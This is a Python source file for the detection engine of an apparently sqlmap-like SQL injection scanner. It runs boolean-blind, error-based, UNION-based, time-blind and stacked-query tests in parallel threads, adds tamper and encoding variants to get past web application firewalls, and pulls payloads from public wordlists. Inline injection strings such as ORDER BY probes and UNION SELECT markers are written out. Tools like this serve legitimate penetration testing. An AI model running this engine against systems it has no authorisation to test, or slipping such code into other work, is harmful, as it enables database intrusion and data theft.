"""Detection engine — parallel threading + tampers wired in + real wordlists.

Key upgrades over v1:
  - ThreadPoolExecutor: injection points tested in parallel
  - Tampers auto-applied per payload (wired into every technique)
  - Real payloads from seclists + PayloadsAllTheThings via WordlistLoader
  - Early-exit: once a point is confirmed vulnerable, skip remaining payloads
  - Thread-safe result collection via Lock
"""

import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass
from enum import Enum

from ..core.requester import Requester
from ..core.injector import Injector, InjectionPoint
from ..core.response import ResponseAnalyzer
from .waf import WAFDetector
from .dbms import DBMSDetector
from ..tampers import apply as tamper_apply
from ..utils.wordlist_loader import WordlistLoader


class VulnType(Enum):
    BOOLEAN_BLIND = "Boolean-based blind"
    ERROR_BASED   = "Error-based"
    UNION_BASED   = "UNION-based"
    TIME_BLIND    = "Time-based blind"
    STACKED       = "Stacked queries"
    OOB           = "Out-of-band"
    SECOND_ORDER  = "Second-order"


@dataclass
class Finding:
    injection_point: InjectionPoint
    vuln_type: VulnType
    payload: str
    dbms: Optional[str]
    confidence: float
    details: Dict


class Detector:
    """Parallel SQLi detection engine with tamper + wordlist integration."""

    def __init__(self, url: str, method: str = 'GET', data: str = None,
                 cookies: str = None, headers: Dict[str, str] = None,
                 proxy: str = None, timeout: int = 30, delay: float = 0,
                 level: int = 1, risk: int = 1, techniques: str = 'BEUST',
                 dbms: str = None, threads: int = 5, verbose: int = 1,
                 tampers: List[str] = None):

        self.url          = url
        self.method       = method
        self.data         = data
        self.cookies      = cookies
        self.headers      = headers or {}
        self.level        = level
        self.risk         = risk
        self.techniques   = techniques.upper()
        self.target_dbms  = dbms
        self.threads      = max(1, threads)
        self.verbose      = verbose
        self.tampers      = tampers or []

        # Each thread gets its own Requester to avoid session conflicts
        self._requester_pool: List[Requester] = [
            Requester(proxy=proxy, timeout=timeout, delay=delay)
            for _ in range(self.threads)
        ]
        self._req_lock = threading.Lock()
        self._req_idx  = 0

        # Shared requester for WAF/baseline (single-threaded)
        self.requester = self._requester_pool[0]

        self.response_analyzer = ResponseAnalyzer()
        self.injector = Injector(
            url=url, method=method, data=data,
            cookies=cookies, headers=headers, level=level
        )
        self.waf_detector  = WAFDetector(self.requester)
        self.dbms_detector = DBMSDetector(self.requester, self.response_analyzer)
        self.wordlist      = WordlistLoader(verbose=verbose)

        # Results (thread-safe)
        self.findings:       List[Finding]   = []
        self.detected_waf:   Optional[str]   = None
        self.detected_dbms:  Optional[str]   = None
        self.baseline_response               = None
        self.baseline_time:  float           = 0
        self._findings_lock = threading.Lock()
        self._dbms_lock     = threading.Lock()

    # ── Thread-safe requester pool ─────────────────────────────────────────────

    def _get_requester(self) -> Requester:
        """Round-robin across requester pool."""
        with self._req_lock:
            r = self._requester_pool[self._req_idx % len(self._requester_pool)]
            self._req_idx += 1
            return r

    # ── Baseline ───────────────────────────────────────────────────────────────

    def _get_baseline(self):
        if self.method == 'POST':
            self.baseline_response, self.baseline_time = self.requester.post(
                self.url, self.data, self.headers,
                self.requester.session.cookies.get_dict()
            )
        else:
            self.baseline_response, self.baseline_time = self.requester.get(
                self.url, self.headers,
                self.requester.session.cookies.get_dict()
            )
        if self.baseline_response:
            self.response_analyzer.set_baseline(self.baseline_response)

    # ── WAF ────────────────────────────────────────────────────────────────────

    def check_waf(self) -> Tuple[bool, Optional[str]]:
        has_waf, waf_name = self.waf_detector.detect(self.url)
        self.detected_waf = waf_name
        return has_waf, waf_name

    # ── Main detection ─────────────────────────────────────────────────────────

    def detect_vulnerabilities(self) -> List[Finding]:
        """Parallel detection across all injection points."""
        self._get_baseline()
        if self.baseline_response is None:
            return []

        if self.cookies:
            for r in self._requester_pool:
                r.set_cookies_from_string(self.cookies)

        points = self.injector.get_injection_points()

        if self.verbose:
            print(f"  [*] Testing {len(points)} injection point(s) "
                  f"with {self.threads} thread(s)")

        if self.threads == 1 or len(points) == 1:
            for point in points:
                self._test_injection_point(point)
        else:
            with ThreadPoolExecutor(max_workers=self.threads) as pool:
                futures = {
                    pool.submit(self._test_injection_point, point): point
                    for point in points
                }
                for future in as_completed(futures):
                    try:
                        future.result()
                    except Exception as e:
                        if self.verbose >= 2:
                            print(f"  [!] Thread error: {e}")

        return self.findings

    # ── Per-point testing ──────────────────────────────────────────────────────

    def _test_injection_point(self, point: InjectionPoint):
        technique_map = {
            'B': self._test_boolean_blind,
            'E': self._test_error_based,
            'U': self._test_union_based,
            'S': self._test_stacked,
            'T': self._test_time_blind,
            'O': self._test_oob,
        }

        for char in self.techniques:
            if char not in technique_map:
                continue

            # Early-exit: skip if this point already confirmed
            with self._findings_lock:
                already = any(str(f.injection_point) == str(point)
                              for f in self.findings)
            if already:
                break

            finding = technique_map[char](point)
            if finding:
                with self._findings_lock:
                    self.findings.append(finding)
                if not self.detected_dbms:
                    self._try_detect_dbms(point, finding)
                if self.verbose:
                    print(f"  [+] {point} → {finding.vuln_type.value} "
                          f"| payload: {finding.payload[:60]}")
                break  # one confirmation per point is enough

    # ── Tamper helper ──────────────────────────────────────────────────────────

    def _apply_tampers(self, payload: str) -> str:
        """Apply configured tamper scripts to a payload."""
        if self.tampers:
            return tamper_apply(payload, self.tampers)
        return payload

    def _payload_variants(self, payload: str) -> List[str]:
        """
        Return payload variants:
          - original
          - tamper-applied (if tampers set)
          - Level-based encoded variants
        """
        variants = [payload]
        if self.tampers:
            variants.append(self._apply_tampers(payload))
        if self.level >= 2:
            from ..utils.encoder import Encoder
            enc = Encoder()
            variants.append(enc.url_encode(payload))
        if self.level >= 3:
            from ..utils.encoder import Encoder
            enc = Encoder()
            variants.append(enc.double_url_encode(payload))
        # Dedupe while preserving order
        seen, result = set(), []
        for v in variants:
            if v not in seen:
                seen.add(v)
                result.append(v)
        return result

    # ── Boolean blind ──────────────────────────────────────────────────────────

    def _test_boolean_blind(self, point: InjectionPoint) -> Optional[Finding]:
        req = self._get_requester()

        # Load real payloads from seclists
        wl_payloads = self.wordlist.load('boolean')

        # Build true/false pairs from wordlist
        # Convention: consecutive pairs = true / false
        wl_pairs = []
        lines = [p.strip() for p in wl_payloads if p.strip()]
        # Also use built-in structured pairs as primary
        from ..core.injector import PayloadGenerator
        builtin_pairs = PayloadGenerator.boolean_payloads()
        # Combine: built-in pairs first, then create pairs from wordlist singles
        all_pairs = list(builtin_pairs)
        for i in range(0, len(lines) - 1, 2):
            all_pairs.append({'true': lines[i], 'false': lines[i+1]})

        for pair in all_pairs:
            for true_variant in self._payload_variants(pair['true']):
                for false_variant in self._payload_variants(pair['false']):
                    true_req  = self.injector.build_request(point, true_variant,  replace=False)
                    false_req = self.injector.build_request(point, false_variant, replace=False)

                    true_resp,  _ = req.request(true_req['method'],  true_req['url'],
                                                 true_req['data'],  true_req['headers'],
                                                 true_req['cookies'])
                    false_resp, _ = req.request(false_req['method'], false_req['url'],
                                                 false_req['data'], false_req['headers'],
                                                 false_req['cookies'])

                    if true_resp and false_resp:
                        analysis = self.response_analyzer.analyze_boolean_response(
                            true_resp, false_resp, self.baseline_response
                        )
                        if analysis['vulnerable']:
                            return Finding(
                                injection_point=point,
                                vuln_type=VulnType.BOOLEAN_BLIND,
                                payload=point.original_value + true_variant,
                                dbms=self.detected_dbms,
                                confidence=0.9,
                                details=analysis
                            )
        return None

    # ── Error based ────────────────────────────────────────────────────────────

    def _test_error_based(self, point: InjectionPoint) -> Optional[Finding]:
        req = self._get_requester()

        baseline_has_error = False
        baseline_error_type = None
        if self.baseline_response:
            baseline_has_error, baseline_error_type = \
                self.response_analyzer.detect_sql_error(self.baseline_response.text)

        # Real payloads from seclists
        wl_payloads = self.wordlist.load('error')
        from ..core.injector import PayloadGenerator
        all_payloads = PayloadGenerator.error_payloads() + wl_payloads

        for payload in all_payloads:
            for variant in self._payload_variants(payload):
                full_req = self.injector.build_request(point, variant)
                resp, _  = req.request(full_req['method'], full_req['url'],
                                        full_req['data'], full_req['headers'],
                                        full_req['cookies'])
                if resp:
                    has_error, dbms = self.response_analyzer.detect_sql_error(resp.text)
                    if has_error:
                        is_new   = not baseline_has_error
                        is_spec  = dbms and dbms != 'generic' and dbms != baseline_error_type
                        if is_new or is_spec:
                            if dbms:
                                with self._dbms_lock:
                                    self.detected_dbms = dbms
                            return Finding(
                                injection_point=point,
                                vuln_type=VulnType.ERROR_BASED,
                                payload=variant,
                                dbms=dbms,
                                confidence=1.0 if (dbms and dbms != 'generic') else 0.8,
                                details={'error_type': dbms}
                            )
        return None

    # ── UNION based ────────────────────────────────────────────────────────────

    def _test_union_based(self, point: InjectionPoint) -> Optional[Finding]:
        col_count = self._detect_column_count(point) or self._detect_columns_by_union(point)
        if col_count:
            verified, payload = self._verify_union(point, col_count)
            if verified:
                return Finding(
                    injection_point=point,
                    vuln_type=VulnType.UNION_BASED,
                    payload=payload,
                    dbms=self.detected_dbms,
                    confidence=0.95,
                    details={'column_count': col_count}
                )
        return None

    def _detect_column_count(self, point: InjectionPoint) -> Optional[int]:
        req = self._get_requester()
        r1, _ = req.request(*_req_args(self.injector.build_request(point, "' ORDER BY 1-- -")))
        if not r1:
            return None
        len1 = len(r1.text)
        for i in [5, 10, 15, 20, 30, 50]:
            r, _ = req.request(*_req_args(self.injector.build_request(point, f"' ORDER BY {i}-- -")))
            if r and abs(len(r.text) - len1) > 100:
                for j in range(1, i):
                    rj, _ = req.request(*_req_args(
                        self.injector.build_request(point, f"' ORDER BY {j}-- -")))
                    if rj and abs(len(rj.text) - len1) > 100:
                        return j - 1 if j > 1 else None
                return i - 1
        return None

    def _detect_columns_by_union(self, point: InjectionPoint) -> Optional[int]:
        import random
        req = self._get_requester()
        for i in range(1, 21):
            marker = f"sqli{random.randint(10000,99999)}test"
            cols   = [f"'{marker}'"] + ['NULL'] * (i - 1)
            payload = f"-1' UNION SELECT {','.join(cols)}-- -"
            r, _ = req.request(*_req_args(
                self.injector.build_request(point, payload, replace=True)))
            if r and marker in r.text:
                return i
        return None

    def _verify_union(self, point: InjectionPoint, columns: int) -> tuple:
        import random
        req    = self._get_requester()
        marker = f"sqli{random.randint(10000,99999)}marker"
        for pos in range(columns):
            cols = ['NULL'] * columns
            cols[pos] = f"'{marker}'"
            payload = f"-1' UNION SELECT {','.join(cols)}-- -"
            r, _ = req.request(*_req_args(
                self.injector.build_request(point, payload, replace=True)))
            if r and marker in r.text:
                return True, payload
        return False, None

    # ── Time blind ─────────────────────────────────────────────────────────────

    def _test_time_blind(self, point: InjectionPoint) -> Optional[Finding]:
        req   = self._get_requester()
        delay = 5

        # Real payloads from seclists
        wl_payloads = self.wordlist.load('time')
        from ..core.injector import PayloadGenerator
        builtin = [{'payload': p['payload'], 'dbms': p['dbms']}
                   for p in PayloadGenerator.time_payloads(delay)]

        # Build combined list: {payload, dbms}
        combined = list(builtin)
        for p in wl_payloads:
            combined.append({'payload': p.strip(), 'dbms': self.target_dbms or 'mysql'})

        for item in combined:
            if self.target_dbms and item.get('dbms') and item['dbms'] != self.target_dbms:
                continue
            for variant in self._payload_variants(item['payload']):
                r, elapsed = req.request(*_req_args(
                    self.injector.build_request(point, variant)))
                analysis = self.response_analyzer.analyze_time_response(
                    elapsed, delay, self.baseline_time)
                if analysis['vulnerable']:
                    with self._dbms_lock:
                        self.detected_dbms = item.get('dbms')
                    return Finding(
                        injection_point=point,
                        vuln_type=VulnType.TIME_BLIND,
                        payload=variant,
                        dbms=item.get('dbms'),
                        confidence=0.8,
                        details=analysis
                    )
        return None

    # ── Stacked ────────────────────────────────────────────────────────────────

    def _test_stacked(self, point: InjectionPoint) -> Optional[Finding]:
        if self.risk < 2:
            return None
        req = self._get_requester()
        from ..core.injector import PayloadGenerator
        for payload in PayloadGenerator.stacked_payloads():
            for variant in self._payload_variants(payload):
                r, elapsed = req.request(*_req_args(
                    self.injector.build_request(point, variant)))
                if r and ('WAITFOR' in payload or 'pg_sleep' in payload):
                    analysis = self.response_analyzer.analyze_time_response(
                        elapsed, 5, self.baseline_time)
                    if analysis['vulnerable']:
                        return Finding(
                            injection_point=point,
                            vuln_type=VulnType.STACKED,
                            payload=variant,
                            dbms=self.detected_dbms,
                            confidence=0.75,
                            details=analysis
                        )
        return None

    # ── OOB ────────────────────────────────────────────────────────────────────

    def _test_oob(self, point: InjectionPoint) -> Optional[Finding]:
        return None  # handled separately via OOBTester in main.py

    # ── DBMS detection ─────────────────────────────────────────────────────────

    def _try_detect_dbms(self, point: InjectionPoint, finding: Finding):
        if finding.dbms:
            with self._dbms_lock:
                self.detected_dbms = finding.dbms
            return
        result = self.dbms_detector.detect(
            self.url,
            content=self.baseline_response.text if self.baseline_response else None,
            injection_point=point,
            injector=self.injector
        )
        if result['detected']:
            with self._dbms_lock:
                self.detected_dbms = result['dbms']

    # ── Results ────────────────────────────────────────────────────────────────

    def get_results(self) -> Dict:
        total_reqs = sum(r.request_count for r in self._requester_pool)
        return {
            'url':             self.url,
            'method':          self.method,
            'waf_detected':    self.detected_waf,
            'dbms_detected':   self.detected_dbms,
            'vulnerabilities': [
                {'parameter':  str(f.injection_point),
                 'type':       f.vuln_type.value,
                 'payload':    f.payload,
                 'dbms':       f.dbms,
                 'confidence': f.confidence,
                 'details':    f.details}
                for f in self.findings
            ],
            'total_findings':  len(self.findings),
            'requests_made':   total_reqs,
            'threads_used':    self.threads,
        }


# ── helper ─────────────────────────────────────────────────────────────────────

def _req_args(req_dict: dict) -> tuple:
    """Unpack request dict into positional args for requester.request()."""
    return (req_dict['method'], req_dict['url'],
            req_dict['data'], req_dict['headers'], req_dict['cookies'])
